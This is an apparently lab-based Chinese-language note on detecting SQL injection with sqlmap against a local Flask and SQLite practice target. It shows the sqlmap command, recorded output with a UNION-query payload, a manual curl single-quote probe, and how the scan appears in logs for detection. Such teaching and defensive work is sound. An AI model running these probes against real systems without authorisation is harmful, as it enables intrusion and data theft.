# sqlmap 基础注入检测（R-WEB-25）

- 适用系统与版本：实测 sqlmap 1.10.10#stable（Kali Rolling 2026.3）；目标为本地 Flask + SQLite 靶场。
- 前提：目标参数疑似存在 SQL 拼接；仅在授权范围测试。
- 占位符：`<TARGET_IP>`、`<TARGET_PORT>`、`<PARAM>`、`<VALUE>`。
- 证据状态：靶场实测（`raw/run2.txt` 的 `sqlmap`、`sqlmap_dbs` 段；`raw/run3.txt` 的 `sqlmap_tables`、`sqlmap_dump` 段）。

## 单参数检测

```bash
# -u 含参数的 URL；--batch 全部默认回答；--level 1 --risk 1 采用最低测试强度；--output-dir 保存日志与导出；--flush-session 清除上次缓存
sqlmap -u 'http://<TARGET_IP>:<TARGET_PORT>/search?q=<VALUE>' --batch --level=1 --risk=1 --output-dir=raw/sqlmap --flush-session </dev/null
```

实测输出要点：

```text
[INFO] GET parameter 'q' appears to be dynamic
[INFO] heuristic (basic) test shows that GET parameter 'q' might be SQL injectable
[INFO] target URL appears to have 3 columns in query
[INFO] GET parameter 'q' is 'Generic UNION query (NULL) - 1 to 10 columns' injectable
Parameter: q (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: q=lab' UNION ALL SELECT NULL,NULL,CONCAT(...)-- HqYt
[INFO] the back-end DBMS is SQLite
```

判读要点：

- `appears to be dynamic` 只说明响应会随参数变化，不等于可注入；需要看到 `is '... ' injectable` 才算命中。
- `3 columns` 来自 `ORDER BY` 自动探测；目标不同列数会变。
- `--level=1 --risk=1` 使用最少请求；实测 SQLite 报错页反复出现 `500 (Internal Server Error) - 52 times`，是字符串拼接的旁证。

## 手工确认报错信号

```bash
# 单引号触发 SQL 错误，确认参数进入查询字符串拼接
curl -sS -i --max-time 10 "http://<TARGET_IP>:<TARGET_PORT>/search?q=lab'"
```

实测：

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
SQL error: unrecognized token: "'"
```

报错页回显数据库错误文本，等同于向攻击者确认注入点；修复方向见 [SQL注入与参数绑定](../SQL注入与参数绑定/README.md)。

## 失败输出与下一分支

- `[CRITICAL] all tested parameters do not appear to be injectable`：参数有过滤或已参数化，回到响应差异分析。
- `--dbs` 在 SQLite 上提示 `on SQLite it is not possible to enumerate databases (use only '--tables')`：直接走 [sqlmap枚举.md](sqlmap枚举.md)。
- 报 `connection timed out`：目标不可达或 WAF 限速。

## 对应检测观测

- 单次运行产生 ~98 个 HTTP 请求，带有 `sqlmap` 默认 User-Agent、随机布尔/时间测试 payload；访问日志中出现 `UNION ALL SELECT`、`CONCAT` 等片段。
- 检测方向：[Suricata流量检测](../../检测响应/Suricata流量检测/README.md)。

## 来源与许可

- sqlmap 1.10.10 实测；sqlmap 为 GPL-2.0 许可。
